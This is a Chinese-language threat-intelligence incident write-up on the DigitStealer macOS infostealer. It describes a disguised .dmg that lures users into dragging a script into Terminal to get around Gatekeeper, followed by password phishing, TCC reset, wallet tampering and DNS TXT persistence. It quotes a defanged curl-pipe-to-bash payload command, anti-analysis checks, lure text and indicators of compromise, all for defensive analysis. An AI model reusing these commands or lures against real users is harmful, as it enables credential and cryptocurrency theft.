# [事件] DigitStealer与窃密家族定制磁盘映像箭头诱导将文件直接拖入终端窗口绕过公证拦截案

* **攻击类型**：macOS 伪装应用磁盘映像（`.dmg`）+ 定制挂载背景引导「拖入终端（Drag-to-Terminal）」或「右键打开（Right-click to Install）」社工绕过 Gatekeeper 公证 + 无落地内存多阶段脚本（Bash / AppleScript / JXA）+ 硬件特征反分析、TCC 权限重置与 LaunchAgent DNS TXT 动态持久化后门
* **活跃时间与地区**：Jamf Threat Labs 于 2025 年 11 月 13 日披露 DigitStealer 深度分析；Moonlock 于 2026 年 6 月 19 日结合 Huntress（6 月 10 日）及 Objective-See 统计披露 `.dmg` 窃密生态持续活跃 · 全球范围（DigitStealer 明确排除了特定系统区域 `NSGlobalDomain AppleLocale`、虚拟机、Intel Mac 及 M1 芯片，定向攻击配备 Apple Silicon M2 及以上芯片的 macOS 设备） · 披露指标：Objective-See 数据显示新披露 macOS 恶意软件中超过 65% 为窃密木马（Infostealer）；DigitStealer 的 `DynamicLake.dmg` 样本在 Jamf 分析时 VirusTotal 检出率为 0（全免杀）；同期 FlutterBridge 战役通过数百条广告分发带真实签名与公证的 `.dmg` 窃密载荷
* **涉事软件与样本**：
  * **DigitStealer 伪装载体与载荷**：
    * 伪装磁盘映像：`DynamicLake.dmg`（仿冒知名 macOS 工具 `DynamicLake`，正版签名 Team ID 为 `XT766AV9R9`，而恶意样本**未签名**，原文标注其哈希为 `5c73987e642b8f8067c2f2b92af9fd923c25b2ec`）
    * 映像内诱导文件：`Drag Into Terminal.msi`（在 macOS 磁盘映像中罕见使用 Windows `.msi` 后缀的纯文本 bash 单行脚本）
    * 分发与仿冒域名：`https[:]//dynamiclake[.]org`；载荷托管域名：`https[:]//67e5143a9ca7d2240c137ef80f2641d6.pages[.]dev/c9c114433040497328fe9212012b1b94.aspx`（滥用 Cloudflare `pages.dev` 静态托管服务）
    * 数据外传与 C2 域名：`https[:]//goldenticketsshop[.]com`（仿冒拼写误植 `goldenticketshop[.]com`），端点 `/api/credentials`、`/api/grabber`，并通过该域名 DNS TXT 记录动态下发持久化后门地址
    * 受篡改桌面钱包：`Ledger Live` / `Ledger Wallet`（`app.asar` 多段拼接覆盖与 `~/Library/Application Support/Ledger Live/app.json` 中 `data.endpoint` 劫持）
  * **同期活跃 `.dmg` 窃密关联家族（Moonlock / Huntress 报告汇总）**：`MacSync`、`AMOS`（Atomic Stealer）、`Odyssey Stealer`（仿冒 ChatGPT）、`FlutterBridge`（借壳注册空壳公司骗取合法 Apple Developer ID 签名与公证，结合 App-to-Web 桥接隐藏恶意活动）
  * **涉及关键系统文件与隐私数据库**：`~/Library/Keychains/login.keychain-db`、`tccutil reset All`（TCC 隐私授权数据库重置）、macOS 备忘录（Notes）、Finder、Telegram `tdata` 目录、OpenVPN 与 Tunnelblick 配置、Chrome/Brave/Edge/Firefox 浏览器数据、Ledger/Electrum/Exodus/Coinomi 等加密钱包

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：仿冒热门桌面应用官网与广告投放分发恶意 `.dmg`

* **行为序列与强迫交互**：
  1. 在 DigitStealer 战役中，攻击者搭建高仿知名 macOS 效率工具 `DynamicLake` 的钓鱼站点 `https[:]//dynamiclake[.]org`，诱导访客下载未签名的 `DynamicLake.dmg` 磁盘映像。
  2. 在更广泛的 macOS `.dmg` 窃密生态中（如 AMOS、Odyssey、MacSync、FlutterBridge），攻击者同样通过搜索引擎广告、社交媒体或仿冒 ChatGPT / 免费软件 / 破解软件站点，诱使用户直接通过浏览器下载 `.dmg` 磁盘映像文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段钓鱼网页的完整文字截图（仅确认以 `"free soft"`（免费软件）、破解软件或仿冒 `DynamicLake`、`ChatGPT` 等正版软件官网为诱饵诱导下载 `.dmg`）。

#### 阶段 2：磁盘映像挂载窗口图文强诱导「拖入终端」或「右键打开」绕过 Gatekeeper

* **行为序列与强迫交互**：
  1. 受害者双击打开下载的 `DynamicLake.dmg` 后，并未看到传统 macOS 安装器常见的“拖入 Applications（应用程序）文件夹”布局。
  2. 挂载窗口将背景图替换为定制的箭头与指引文字，在左侧放置名为 `Drag Into Terminal.msi` 的文件图标，右侧放置系统终端图标替身，诱导用户将该文件直接拖入终端窗口并回车执行。由于终端由用户主动交互式启动命令，该操作彻底绕过了 macOS Gatekeeper 对未签名/未公证应用的隔离拦截。
  3. Moonlock 同期监测到的同类恶意 `.dmg` 变种还采用另一类同源社工图谱：在挂载窗背景写明 `"right-click to install"`（右键点击以安装），诱使受害者主动为未公证恶意 Mach-O 可执行文件添加 Gatekeeper 安全例外。
* **真实诱骗原话 / 界面文案**：

> **【磁盘映像挂载窗口背景图及文件命名诱导原话】**
> * 诱饵文件名：`Drag Into Terminal.msi`（“拖入终端.msi”）
> * 同类 `.dmg` 挂载窗口通用诱骗指引（Moonlock 披露）：`"Drag this to your Terminal to install"`（“将此文件拖入你的终端以完成安装”）、`"right-click to install"`（“右键点击以安装”）

#### 阶段 3：内存级硬件/区域筛选，弹窗骗取开机密码并调用 `tccutil` 强迫授权

* **行为序列与强迫交互**：
  1. `Drag Into Terminal.msi` 内含一行 `curl -fsSL ... | bash` 指令，拉取托管于 Cloudflare `pages.dev` 的 Base64 + `gunzip` 混淆脚本并在内存中执行。
  2. 脚本首先读取 `NSGlobalDomain AppleLocale` 核验系统国家/地区，若命中预设排除区域则直接退出；随后连续调用 4 条 `sysctl` 指令探测 ARM 硬件特性（`FEAT_BTI`、`FEAT_SSBS`、`FEAT_ECV`、`FEAT_RPRES`），借此屏蔽所有虚拟机、Intel 架构 Mac 乃至 Apple M1 设备，仅放行 M2 及以上真机环境。
  3. 确认处于真实 M2+ 目标主机后，投放器使用 `nohup curl -fSsl` 即使在终端窗口被关闭后仍保持后台拉取 4 个独立内存载荷（分别交由 `osascript`、`osascript -l JavaScript` 及 `bash` 执行）。
  4. **Payload 1（明文 AppleScript）弹窗与 TCC 清空逼授**：首先弹出系统样式对话框骗取用户开机密码；拿到密码后调用 `tccutil reset All` 清空系统隐私授权状态（TCC 数据库），迫使系统重新弹出对 Finder 与 Notes（备忘录）等敏感目录的访问授权确认框，诱导用户点击允许。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * DigitStealer 第一阶段 AppleScript 载荷在后台静默运行前，会向受害者弹出仿冒系统密码提示框索取登录密码；在执行 `tccutil reset All` 重置 macOS TCC 隐私数据库后，触发系统原生权限询问框要求允许访问 `Finder` 与 `Notes`（备忘录）。

#### 阶段 4：全量窃密、Ledger Live 钱包三段式替换与 DNS TXT 持久化回连

* **行为序列与强迫交互**：
  1. **Payload 1 文件与密码回传及 ASAR 拼接篡改**：将捕获并验证通过的密码追加保存至本地隐藏文件 `~/..txt`，连同 `Desktop`、`Documents`、`Downloads` 小文件及纯文本 Notes 打包上传至 `https[:]//goldenticketsshop[.]com/api/credentials` 与 `/api/grabber`。随后拉取 `ledgerScriptURL` 脚本，分三段下载组件并在本地拼接还原出木马版 `app.asar`，替换正版 Ledger Wallet/Ledger Live 包内资源（将 `package.json` 改回旧名 `Ledger Live` 并降级版本号），借分片合并规避单文件查杀。
  2. **Payload 2（高混淆 JXA）深度资产收割**：打包窃取 Chrome、Brave、Edge、Firefox 等浏览器数据、Ledger/Electrum/Exodus/Coinomi 等加密钱包、系统钥匙串 `~/Library/Keychains/login.keychain-db`、OpenVPN 与 Tunnelblick 配置及 Telegram `tdata` 目录。
  3. **Payload 3（JXA 钱包端点劫持）**：强行终止正在运行的 Ledger Live 进程，读取 `~/Library/Application Support/Ledger Live/app.json`，篡改其中 `data.endpoint` 为攻击者控制的 URL、设备 ID 与硬件标识后写回磁盘，以进一步窃取助记词或下发恶意配置。
  4. **Payload 4（LaunchAgent + DNS TXT 动态持久化后门）**：通过 `bash` 释放并加载用户级 LaunchAgent，该自启动项不硬编码静态载荷，而是每次运行实时查询 `goldenticketsshop[.]com` 的 DNS TXT 记录获取下一跳后门地址，拉取并运行一段无限循环的混淆 JXA 驻留代理——大约每 10 秒携带 MD5 哈希后的系统硬件 UUID 向 `https[:]//goldenticketsshop.com` 轮询一次，接收并执行新的 AppleScript 或 JavaScript 指令。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的额外交互话术（后台静默数据外传与持久化轮询）。

---


![阶段 4 实景（报告原图）：Malwarebytes for Mac 扫描器检出 DigitStealer 样本截图（标记为 MacOS.Stealer.DigitStealer，显示 /Users/mblabs/Downloads/ 下 4832942ec7d8a... 与 da99f7570b37d... 文件）](../../../../assets/report_screenshots/p1_perm/www-malwarebytes-com-ec02b1d5f4_6d9d89d2.png)

### 真实样本静态逆向与代码对抗特征

* **阶段 1 诱导文件 `Drag Into Terminal.msi` 核心命令**：
  ```bash
  curl -fsSL https[:]//67e5143a9ca7d2240c137ef80f2641d6.pages[.]dev/c9c114433040497328fe9212012b1b94.aspx | bash
  ```
* **Apple Silicon M2+ 硬件特性反分析（`sysctl` 检测）**：
  ```bash
  sysctl -n hw.optional.arm.FEAT_BTI    # returns 1 on Apple Silicon M2 or higher
  sysctl -n hw.optional.arm.FEAT_SSBS   # exits if Speculative Store Bypass Safe is not present
  sysctl -n hw.optional.arm.FEAT_ECV    # exits if Enhanced Counter Virtualization is missing
  sysctl -n hw.optional.arm.FEAT_RPRES  # exits if the Rounding Mode Preserved feature is not implemented
  ```
* **防终端关闭持久化加载与隐私库重置**：
  - 使用 `nohup curl -fSsl` 将 4 个内存载荷分别管道送入 `osascript`、`osascript -l JavaScript` 与 `bash`。
  - 调用 `tccutil reset All` 重置 macOS TCC 数据库状态，并在 `~/..txt` 暂存校验成功的开机密码。
  - 通过 DNS TXT 记录（查询 `goldenticketsshop[.]com`）动态解析后门载荷地址，实现每 10 秒带 MD5(Hardware UUID) 心跳轮询的 LaunchAgent 持久化。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [DigitStealer: In-Depth Analysis of a New macOS Infostealer - Jamf Threat Labs](https://www.jamf.com/blog/jtl-digitstealer-macos-infostealer-analysis)
  * [Downloaded a Mac app? It could be an infostealer in disguise - Moonlock](https://moonlock.com/mac-apps-infostealer-in-disguise)
* 同案合并归档补充哈希（源自合并前同实例条目 `[事件] 无签名DynamicLake.dmg伪装Mac灵动岛美化工具诱导用户执行拖入终端操作绕过Gatekeeper窃取云与开发凭据案.md`）：`3e20ddb90291ac17cef9913edd5ba91cd95437da86e396757c9d871a82b1282a`、`42d51feea16eac568989ab73906bbfdd41641ee3752596393a875f85ecf06417`、`da99f7570b37ddb3d4ed650bc33fa9fbfb883753b2c212704c10f2df12c19f63`
* [Hunting Infostealers - macOS Threats: DynamicLake.dmg Drag-into-Terminal Gatekeeper Bypass - Microsoft Defender Experts](https://techcommunity.microsoft.com/blog/microsoft-defender-experts/hunting-infostealers---macos-threats/4494435)
* [Mac users warned about new DigitStealer information stealer - Malwarebytes](https://www.malwarebytes.com/blog/news/2025/11/mac-users-warned-about-new-digitstealer-information-stealer)
